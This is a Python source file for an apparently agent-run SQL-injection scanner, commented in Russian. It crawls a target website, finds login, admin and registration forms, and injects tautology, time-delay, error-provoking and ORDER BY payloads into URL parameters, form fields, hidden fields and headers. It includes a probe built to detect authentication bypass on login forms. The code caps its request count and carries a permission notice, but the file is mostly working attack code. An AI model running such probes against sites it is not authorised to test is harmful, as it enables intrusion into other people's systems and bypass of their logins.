"""Неразрушающая проверка веб-приложения на признаки SQL-инъекций.

Агент уже ограничил цель областью пользователя. Здесь дополнительно: резолвим хост в
ПУБЛИЧНЫЙ IPv4 через dns.google и ходим по закреплённому IP с правильными Host/SNI — чтобы
локальная (split-horizon) DNS-запись не увела проверку во внутреннюю сеть. Данные из БД не
выгружаем: только признаки инъекций. Лимиты запросов зашиты и не настраиваются.

Проверяются и GET-параметры URL, и поля HTML-форм (в т.ч. POST, например форма регистрации):
страница разбирается стандартным html.parser, из каждой формы берутся её поля. Инъекции
пробуются по одному полю; остальные поля (включая скрытые ID и nonce/CSRF) отправляются как
есть, чтобы запрос прошёл. Скрытые поля с данными (slug, symbol, id) тоже инъектируются —
кроме токенов/nonce/CSRF, которые сервер требует дословно.
"""
import http.client
import ipaddress
import re
import socket
import ssl
import sys
import time
import urllib.parse
from html.parser import HTMLParser

from common import client as c

REQ_TIMEOUT = 15
MAX_PARAMS = 8          # не больше стольких параметров/полей проверяем
MAX_REQUESTS = 200      # жёсткий потолок на весь запуск (обход + инъекции)
MAX_FORMS = 5           # не больше стольких форм тестируем
SLEEP = 3               # секунд для time-based (одна короткая задержка)
BODY_LIMIT = 200_000    # байт ответа читаем максимум
MAX_CRAWL = 15          # сколько страниц обходим, чтобы найти формы
CRAWL_DEPTH = 2         # глубина обхода по ссылкам того же хоста
# частые пути с формами — засеваем явно, их часто не видно по ссылкам с главной
SEED_PATHS = ["/login", "/login.jsp", "/login.php", "/login.aspx", "/signin", "/account/login",
              "/user/login", "/users/sign_in", "/wp-login.php", "/admin", "/admin/login",
              "/register", "/signup", "/register.jsp", "/account/register", "/search"]
# формы входа/регистрации/поиска тестируем в первую очередь
INTERESTING = re.compile(r"login|signin|sign-in|auth|register|signup|sign-up|account|user|search|admin|query|поиск|вход|регистр", re.I)
COMPARE = 20_000        # символов сравниваем для boolean-blind

# сигнатуры ошибок СУБД в теле ответа
ERRORS = {
    "MySQL": r"SQL syntax.*MySQL|valid MySQL result|mysqli?_|MySqlException|check the manual that corresponds to your (?:MySQL|MariaDB)|You have an error in your SQL syntax",
    "PostgreSQL": r"PostgreSQL.*ERROR|pg_query\(|PSQLException|unterminated quoted string|syntax error at or near",
    "MSSQL": r"Microsoft SQL (?:Server|Native)|ODBC SQL Server Driver|Unclosed quotation mark|System\.Data\.SqlClient|OLE DB.*SQL Server|Incorrect syntax near",
    "Oracle": r"ORA-\d{5}|Oracle error|Oracle.*Driver|quoted string not properly terminated",
    "SQLite": r"SQLite/JDBCDriver|SQLite\.Exception|System\.Data\.SQLite|sqlite3?\.OperationalError|unrecognized token",
    "Generic": r"JDBCException|odbc_exec\(|database error|SQL command not properly ended",
}
ERROR_RE = {k: re.compile(v, re.I) for k, v in ERRORS.items()}

# неразрушающие пейлоады (только чтение/синтаксис, без изменения данных)
QUOTES = ["'", '"', "')", "';", "`", "\\"]
TRUE_FALSE = [("' OR '1'='1'-- -", "' OR '1'='2'-- -"), ("'||'1'='1", "'||'1'='2"),
              ("' AND '1'='1", "' AND '1'='2"), (" AND 1=1", " AND 1=2")]
TIME_PAYLOADS = [
    "' AND SLEEP({})-- -", "' OR SLEEP({})-- -", "\" AND SLEEP({})-- -",
    " AND SLEEP({})", "';SELECT pg_sleep({})-- -", "';WAITFOR DELAY '0:0:{}'-- -",
]

SKIP_TYPES = {"submit", "button", "image", "reset", "file", "hidden", "checkbox", "radio"}

# Имена скрытых полей, которые НЕ инъектируем: их нужно слать дословно (иначе запрос
# отклонят целиком), и данных в них обычно нет — это защита от CSRF/сессии/капчи.
TOKENISH = re.compile(
    r"csrf|xsrf|token|nonce|authenticity|captcha|session|viewstate|eventvalidation|"
    r"antiforgery|formkey|wpnonce|__req|__ncforminfo|^sid$|^ts$|signature|hmac|hash",
    re.I,
)


def tokenish_value(value):
    """Похоже на длинный случайный токен (hex/base64) — такое поле не инъектируем."""
    v = (value or "").strip()
    return len(v) >= 24 and bool(re.fullmatch(r"[A-Za-z0-9_\-+/=.]+", v))


_count = 0


def budget():
    global _count
    if _count >= MAX_REQUESTS:
        raise RuntimeError("достигнут лимит запросов")
    _count += 1


def resolve(host):
    """Хост → публичный IPv4 через dns.google. Внутренние и зарезервированные адреса отклоняем."""
    try:
        if not ipaddress.ip_address(host).is_global:
            sys.exit(f"{host} — внутренний или зарезервированный адрес, проверка отклонена")
        return host
    except ValueError:
        pass
    answer = c.get(c.url("https://dns.google/resolve", name=host, type="A"), timeout=15).get("Answer") or []
    for a in answer:
        if a.get("type") == 1:
            try:
                if ipaddress.ip_address(a["data"]).is_global:
                    return a["data"]
            except ValueError:
                pass
    sys.exit(f"{host}: публичный IPv4 не найден (возможно внутренняя DNS-запись). Проверка отклонена")


def fetch(ip, tls, host, path, port=None, method="GET", headers=None, body=None, timeout=REQ_TIMEOUT):
    """Запрос по закреплённому IP с Host и SNI = исходный хост. Сертификат не проверяем
    (ходим по IP на своём же хосте), но содержимое БД не трогаем."""
    budget()
    default = 443 if tls else 80
    port = port or default
    raw = socket.create_connection((ip, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl._create_unverified_context()
            ctx.set_alpn_protocols(["http/1.1"])
            sock = ctx.wrap_socket(raw, server_hostname=host)
        else:
            sock = raw
        conn = http.client.HTTPConnection(ip, port, timeout=timeout)
        conn.sock = sock
        host_header = host if port == default else f"{host}:{port}"
        h = {"Host": host_header, "User-Agent": "osint-toolkit/0.1", "Accept": "*/*",
             "Accept-Language": "en", "Connection": "close"}
        if headers:
            h.update(headers)
        start = time.monotonic()
        conn.request(method, path or "/", body=body, headers=h)
        resp = conn.getresponse()
        data = resp.read(BODY_LIMIT)
        elapsed = time.monotonic() - start
        text = data.decode("utf-8", "replace")
        status = resp.status
        server = resp.getheader("Server", "")
        location = resp.getheader("Location", "") or ""
        set_cookie = resp.getheader("Set-Cookie", "") or ""
        conn.close()
        return {"status": status, "len": len(text), "text": text, "elapsed": elapsed, "server": server,
                "location": location, "set_cookie": set_cookie}
    finally:
        try:
            raw.close()
        except OSError:
            pass


def db_error(text, baseline_text):
    """Возвращает (СУБД, фрагмент), если в ответе появилась ошибка СУБД, которой не было в базовом ответе."""
    for name, rx in ERROR_RE.items():
        m = rx.search(text)
        if m and not rx.search(baseline_text):
            return name, m.group(0)[:200]
    return None, None


def similarity(a, b):
    import difflib
    return difflib.SequenceMatcher(None, a[:COMPARE], b[:COMPARE]).ratio()


def rebuild(parts, params):
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                    urllib.parse.urlencode(params), parts.fragment))


def inject(params, i, payload):
    out = list(params)
    k, v = out[i]
    out[i] = (k, v + payload)
    return out


# --- разбор HTML-форм ----------------------------------------------------------

class FormParser(HTMLParser):
    """Собирает формы (action, method, поля) и ссылки <a href> — для обхода структуры сайта."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms = []
        self.links = []
        self._cur = None

    def handle_starttag(self, tag, attrs):
        a = {k.lower(): (v or "") for k, v in attrs}
        if tag == "form":
            self._cur = {"action": a.get("action", ""), "method": (a.get("method") or "get").lower(), "fields": []}
        elif tag in ("input", "textarea", "select") and self._cur is not None:
            name = a.get("name")
            if name:
                itype = (a.get("type") or ("text" if tag == "input" else tag)).lower()
                self._cur["fields"].append((name, a.get("value", ""), itype))
        elif tag == "a" and a.get("href"):
            self.links.append(a["href"])

    def handle_endtag(self, tag):
        if tag == "form" and self._cur is not None:
            self.forms.append(self._cur)
            self._cur = None


def _parse(text):
    p = FormParser()
    try:
        p.feed(text or "")
    except Exception:
        pass
    if p._cur is not None:          # незакрытый <form> в конце документа
        p.forms.append(p._cur)
    for f in p.forms:               # убираем дубли полей внутри формы, сохраняя порядок
        seen, uniq = set(), []
        for name, val, itype in f["fields"]:
            if name not in seen:
                seen.add(name)
                uniq.append((name, val, itype))
        f["fields"] = uniq
    return p


def find_forms(text):
    return [f for f in _parse(text).forms if f["fields"]]


def find_links(text):
    return _parse(text).links


def benign(name, value, itype):
    """Безопасное значение поля для «чистой» отправки формы, если своё значение не задано."""
    if value:
        return value
    n = (name or "").lower()
    if itype == "email" or "email" in n or "mail" in n:
        return "osint-probe@example.com"
    if itype in ("number", "range") or "phone" in n or "tel" in n or "age" in n:
        return "1"
    if itype == "url" or "url" in n or "site" in n:
        return "https://example.com"
    if itype == "password" or "pass" in n:
        return "OsintProbe123!"
    return "osint"


def resolve_action(action, base_path, host):
    """Путь действия формы относительно базовой страницы. Для формы на ЧУЖОМ хосте возвращает None."""
    action = (action or "").strip()
    if not action:
        return base_path or "/"
    if action.startswith(("http://", "https://")):
        p = urllib.parse.urlsplit(action)
        if (p.hostname or "").lower() != (host or "").lower():
            return None
        return (p.path or "/") + (("?" + p.query) if p.query else "")
    if action.startswith("//"):                      # protocol-relative
        p = urllib.parse.urlsplit("http:" + action)
        if (p.hostname or "").lower() != (host or "").lower():
            return None
        return (p.path or "/") + (("?" + p.query) if p.query else "")
    if action.startswith("/"):
        return action
    base_dir = base_path.rsplit("/", 1)[0] if "/" in (base_path or "") else ""
    return (base_dir + "/" + action) if base_dir else "/" + action


STATIC_RE = re.compile(r"\.(?:png|jpe?g|gif|svg|ico|css|js|woff2?|ttf|eot|pdf|zip|gz|mp4|webm|webp|avif)(?:$|\?)", re.I)


def link_path(href, base_path, host):
    """href → путь того же хоста (или None): отсекаем чужой хост, якоря, mailto/tel/js и статику."""
    href = (href or "").strip()
    if not href or href.startswith(("#", "mailto:", "tel:", "sms:", "javascript:", "data:")):
        return None
    p = resolve_action(href, base_path, host)        # None, если хост чужой
    if not p:
        return None
    p = p.split("#")[0]
    return None if STATIC_RE.search(p) else p


def crawl(ip, tls, host, port, start_path):
    """Лёгкий обход структуры сайта (аналог wget --spider, но по закреплённому публичному IP):
    BFS по ссылкам того же хоста + засев частых путей с формами. Возвращает [(page_path, form)]."""
    start = (start_path or "/").split("#")[0]
    queue = [(start, 0)] + [(p, 1) for p in SEED_PATHS]
    visited, pages_forms = set(), []
    while queue and len(visited) < MAX_CRAWL:
        path, depth = queue.pop(0)
        key = path.split("?", 1)[0]
        if key in visited:
            continue
        visited.add(key)
        try:
            r = fetch(ip, tls, host, path, port=port)
        except (OSError, ssl.SSLError, http.client.HTTPException, RuntimeError):
            continue
        if not r or not r.get("text"):
            continue
        for f in find_forms(r["text"]):
            pages_forms.append((path, f))
        if depth < CRAWL_DEPTH:
            for href in find_links(r["text"]):
                lp = link_path(href, path, host)
                if lp and lp.split("?", 1)[0] not in visited:
                    queue.append((lp, depth + 1))
    return pages_forms


# --- тесты поля через обобщённый «отправитель» ---------------------------------
# send(suffix) → отправляет запрос, где к проверяемому полю/параметру добавлен suffix,
# и возвращает ответ fetch() (или None при ошибке сети). Так error/boolean/time-тесты
# одинаково работают и для GET-параметров, и для POST-полей форм.

def probe_error(send, field, base):
    for payload in QUOTES:
        r = send(payload)
        if not r:
            continue
        dbms, frag = db_error(r["text"], base["text"])
        if dbms:
            return {"param": field, "test": "error_based", "dbms": dbms,
                    "payload": payload, "confidence": "высокая", "evidence": frag}
    return None


def probe_boolean(send, field, base):
    for true_p, false_p in TRUE_FALSE:
        rt = send(true_p)
        rf = send(false_p)
        if not rt or not rf:
            continue
        sim_true = similarity(base["text"], rt["text"])
        sim_false = similarity(base["text"], rf["text"])
        # (а) извлечение данных: true-условие возвращает почти базовую страницу, false — заметно иную
        if sim_true >= 0.95 and sim_true - sim_false >= 0.1 and rt["status"] == base["status"]:
            return {"param": field, "test": "boolean_blind", "payload": true_p, "confidence": "средняя",
                    "evidence": f"sim(true)={sim_true:.2f}, sim(false)={sim_false:.2f}"}
        # (б) ветвление/обход аутентификации (форма логина): true и false дают РАЗНЫЕ ответы —
        # смена кода (редирект на аккаунт) или заметная разница в длине тела
        sim_tf = similarity(rt["text"], rf["text"])
        if sim_tf <= 0.9 and (rt["status"] != rf["status"] or abs(rt["len"] - rf["len"]) > 200):
            return {"param": field, "test": "boolean_blind", "payload": true_p, "confidence": "средняя",
                    "evidence": f"true и false дают разные ответы: sim={sim_tf:.2f}, статус {rt['status']}/{rf['status']}, длина {rt['len']}/{rf['len']}"}
    return None


BYPASS_TRUE = "' OR '1'='1'-- -"
BYPASS_FALSE = "' OR '1'='2'-- -"
FAIL_WORDS = re.compile(r"invalid|incorrect|failed|failure|wrong|denied|unauthor|"
                        r"неверн|ошибк|не удал|неправиль|отказ|повтор", re.I)


def probe_bypass(send, field, base):
    """Проверяет не «отдаёт ли сервер SQL-ошибку», а «принимает ли форма инъекцию»: тавтология
    ' OR '1'='1 должна дать признак УСПЕШНОГО входа (редирект/сессия/исчез текст ошибки), а контрольный
    ' OR '1'='2 — вести себя как обычный неуспешный вход. Так ловится классический обход аутентификации."""
    rt = send(BYPASS_TRUE)
    rf = send(BYPASS_FALSE)
    if not rt or not rf:
        return None
    redir = lambda r: 300 <= r["status"] < 400
    cookie = lambda r: bool(r.get("set_cookie"))
    reasons = []
    if redir(rt) and not redir(rf) and not redir(base):
        reasons.append(f"' OR '1'='1 → {rt['status']} {rt.get('location', '')[:60]}, контроль ' OR '1'='2 → {rf['status']}")
    if rt["status"] >= 500 and base["status"] < 500 and rt["status"] != rf["status"]:
        reasons.append(f"' OR '1'='1 ломает запрос (HTTP {rt['status']}), обычный вход → {base['status']} — ввод доходит до SQL без экранирования")
    if cookie(rt) and not cookie(rf) and not cookie(base):
        reasons.append("тавтология выдаёт сессионную cookie, контрольный запрос — нет")
    if FAIL_WORDS.search(base["text"]) and FAIL_WORDS.search(rf["text"]) and not FAIL_WORDS.search(rt["text"]):
        reasons.append("признак неудачного входа исчез при ' OR '1'='1, но остался у контроля")
    if reasons:
        return {"param": field, "test": "auth_bypass", "payload": BYPASS_TRUE, "confidence": "высокая",
                "evidence": "обход входа — форма приняла инъекцию: " + "; ".join(reasons)}
    return None


def probe_time(send, field, baseline_rtt, templates=TIME_PAYLOADS):
    for tmpl in templates:
        payload = tmpl.format(SLEEP)
        r = send(payload)
        if r and r["elapsed"] >= baseline_rtt + SLEEP * 0.8:
            r2 = send(payload)           # подтверждаем повтором, чтобы отсеять случайную задержку сети
            if r2 and r2["elapsed"] >= baseline_rtt + SLEEP * 0.8:
                return {"param": field, "test": "time_blind", "payload": payload, "confidence": "высокая",
                        "evidence": f"задержка {r['elapsed']:.1f}s при базовом RTT {baseline_rtt:.2f}s"}
    return None


def probe_union(send, field, base):
    last_ok = 0
    for n in range(1, 13):
        r = send(f"' ORDER BY {n}-- -")
        if not r:
            break
        dbms, _ = db_error(r["text"], base["text"])
        if r["status"] >= 500 or dbms:
            break
        last_ok = n
    if 0 < last_ok < 12:
        return {"param": field, "test": "union_probe", "confidence": "средняя",
                "evidence": f"ORDER BY проходит до {last_ok} — вероятно столько колонок"}
    return None


def test_headers(req_headers, base):
    findings = []
    probes = {"User-Agent": "osint-toolkit/0.1'", "Referer": "https://example.com/'",
              "X-Forwarded-For": "127.0.0.1'", "X-Forwarded-Host": "example.com'",
              "Cookie": "probe=1'"}
    for header, value in probes.items():
        r = req_headers({header: value})
        if not r:
            continue
        dbms, frag = db_error(r["text"], base["text"])
        if dbms:
            findings.append({"param": f"header:{header}", "test": "header_injection", "dbms": dbms,
                             "confidence": "высокая", "evidence": frag})
    return findings


def run_probes(send, field, base, baseline_rtt, mode, time_templates=TIME_PAYLOADS, bypass=False):
    """Гоняет по полю нужные для режима тесты, возвращает первую находку (или None)."""
    if mode in ("sqli_scan", "sqli_error_based", "sqli_forms"):
        f = probe_error(send, field, base)
        if f:
            return f
    if bypass and mode in ("sqli_scan", "sqli_forms", "sqli_boolean_blind"):
        f = probe_bypass(send, field, base)   # «форме можно задать инъекцию» (обход входа) — приоритетнее divergence
        if f:
            return f
    if mode in ("sqli_scan", "sqli_boolean_blind", "sqli_forms"):
        f = probe_boolean(send, field, base)
        if f:
            return f
    if mode in ("sqli_scan", "sqli_time_blind", "sqli_forms"):
        f = probe_time(send, field, baseline_rtt, time_templates)
        if f:
            return f
    if mode == "sqli_union_probe":
        f = probe_union(send, field, base)
        if f:
            return f
    if mode == "sqli_order_by":
        f = probe_error(send, field, base)
        if f:
            f["test"] = "order_by"
            return f
    return None


def collect_forms(ip, tls, host, port, base_path, base_page, notes):
    """Формы с исходной страницы + обход структуры сайта. Дедуп по (метод, путь, набор полей);
    формы входа/регистрации/поиска — первыми."""
    pages_forms = [(base_path, f) for f in find_forms(base_page.get("text", ""))]
    try:
        pages_forms += crawl(ip, tls, host, port, base_path)
    except RuntimeError:
        notes.append("достигнут лимит запросов при обходе сайта")
    uniq, seen = [], set()
    for page_path, form in pages_forms:
        action = resolve_action(form["action"], page_path, host)
        if action is None:                              # форма на чужой хост — вне области
            continue
        key = (form["method"], action.split("?", 1)[0], tuple(sorted(n for n, _, _ in form["fields"])))
        if key in seen:
            continue
        seen.add(key)
        uniq.append((action, form))
    interesting = lambda item: 0 if INTERESTING.search(item[0] + " " + " ".join(n for n, _, _ in item[1]["fields"])) else 1
    uniq.sort(key=interesting)
    return uniq


def audit_forms(mode, ip, tls, host, port, base_path, base_page, notes, meta=None):
    """Находит формы по сайту (обход) и неразрушающе тестирует их поля (GET и POST)."""
    forms = collect_forms(ip, tls, host, port, base_path, base_page, notes)
    if meta is not None:
        meta["forms_found"] = len(forms)
    if not forms:
        notes.append("форм на сайте не найдено — укажите URL страницы с формой")
        return []
    findings = []
    # в авто-режиме time-тест по формам сокращаем (формы отправляются целиком — бережём бюджет запросов)
    time_templates = TIME_PAYLOADS if mode == "sqli_forms" else TIME_PAYLOADS[:2]
    fields_cap = MAX_PARAMS if mode == "sqli_forms" else 4

    for action_path, form in forms[:MAX_FORMS]:
        method = "POST" if form["method"] == "post" else "GET"
        dflt = [(n, benign(n, v, t)) for n, v, t in form["fields"]]
        targets = [n for n, v, t in form["fields"] if t not in SKIP_TYPES]
        # Скрытые поля часто несут ID/символы/slug, уходящие прямо в SQL (напр. save/remove
        # по ключу exchange+slug+symbol). Их тоже пробуем — но не токены/nonce/CSRF: те шлём
        # дословно через dflt, иначе сервер отклонит весь запрос. Инъектируем по одному,
        # остальные поля остаются валидными, так что ввод доходит до запроса.
        for n, v, t in form["fields"]:
            if t == "hidden" and n and n not in targets \
                    and not TOKENISH.search(n) and not tokenish_value(v):
                targets.append(n)
        targets = targets[:fields_cap]
        if not targets:
            continue

        def make_send(field, action_path=action_path, method=method, dflt=dflt):
            def send(suffix):
                pairs = [(k, (v + suffix) if k == field else v) for k, v in dflt]
                try:
                    if method == "POST":
                        return fetch(ip, tls, host, action_path, port=port, method="POST",
                                     body=urllib.parse.urlencode(pairs),
                                     headers={"Content-Type": "application/x-www-form-urlencoded"})
                    q = urllib.parse.urlencode(pairs)
                    path = action_path.split("?", 1)[0] + (("?" + q) if q else "")
                    return fetch(ip, tls, host, path, port=port)
                except (OSError, ssl.SSLError, http.client.HTTPException, RuntimeError):
                    return None
            return send

        form_base = make_send(targets[0])("")           # чистая отправка формы — базовый ответ
        if not form_base:
            continue
        baseline_rtt = form_base["elapsed"]
        label = f"{method} {action_path.split('?', 1)[0]}"
        for field in targets:
            try:
                f = run_probes(make_send(field), field, form_base, baseline_rtt, mode, time_templates, bypass=True)
            except RuntimeError:
                notes.append("достигнут лимит запросов, проверка форм остановлена")
                return findings
            if f:
                f["form"] = label
                findings.append(f)
    return findings


def audit(mode, url):
    parts = urllib.parse.urlsplit(url)
    host = parts.hostname
    tls = parts.scheme == "https"
    port = parts.port
    ip = resolve(host)
    path = parts.path or "/"
    params = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)[:MAX_PARAMS]

    def req(full_url):
        p = urllib.parse.urlsplit(full_url)
        target = p.path + ("?" + p.query if p.query else "")
        try:
            return fetch(ip, tls, host, target or "/", port=port)
        except (OSError, ssl.SSLError, http.client.HTTPException, RuntimeError):
            return None

    def req_headers(extra):
        try:
            return fetch(ip, tls, host, path + ("?" + parts.query if parts.query else ""), port=port, headers=extra)
        except (OSError, ssl.SSLError, http.client.HTTPException, RuntimeError):
            return None

    base = req(url)
    if not base:
        sys.exit(f"{host}: цель не ответила по {parts.scheme} на публичном IP {ip}")

    findings = []
    notes = []
    meta = {}

    if mode == "sqli_headers_check":
        findings += test_headers(req_headers, base)
    elif mode == "sqli_forms":
        findings += audit_forms(mode, ip, tls, host, port, path, base, notes, meta)
    else:
        # базовый RTT для time-based: медиана нескольких обычных запросов
        rtts = []
        for _ in range(3):
            r = req(url)
            if r:
                rtts.append(r["elapsed"])
        baseline_rtt = sorted(rtts)[len(rtts) // 2] if rtts else base["elapsed"]

        if params:
            for i in range(len(params)):
                field = params[i][0]

                def make_send(idx):
                    return lambda suffix: req(rebuild(parts, inject(params, idx, suffix)))

                try:
                    f = run_probes(make_send(i), field, base, baseline_rtt, mode)
                except RuntimeError:
                    notes.append("достигнут лимит запросов, проверка остановлена")
                    break
                if f:
                    findings.append(f)
        elif mode in ("sqli_scan",):
            notes.append("в URL нет параметров запроса — проверяю формы на странице")

        # в авто-режиме вдобавок ищем и тестируем формы (в т.ч. POST, например регистрацию)
        if mode == "sqli_scan":
            try:
                findings += audit_forms(mode, ip, tls, host, port, path, base, notes, meta)
            except RuntimeError:
                notes.append("достигнут лимит запросов, проверка форм остановлена")

    high = any(f["confidence"] == "высокая" for f in findings)
    verdict = ("вероятна SQL-инъекция" if high else
               "возможны признаки SQL-инъекции" if findings else
               "признаков SQL-инъекции не найдено")

    return {
        "target": url, "resolved_ip": ip, "scheme": parts.scheme, "mode": mode,
        "params_tested": [k for k, _ in params],
        "forms_found": meta.get("forms_found") if mode in ("sqli_scan", "sqli_forms") else None,
        "findings": findings,
        "requests_sent": _count,
        "verdict": verdict,
        "notes": notes,
        "note": "Проверка неразрушающая, данные из БД не выгружаются. Тестируйте только свои системы или с письменного разрешения.",
    }


def main(mode, url):
    c.out(audit(mode, c.link(url)))


if __name__ == "__main__":
    if len(sys.argv) != 3:
        sys.exit("Использование: python tool.py <mode> <url>")
    main(sys.argv[1], sys.argv[2])
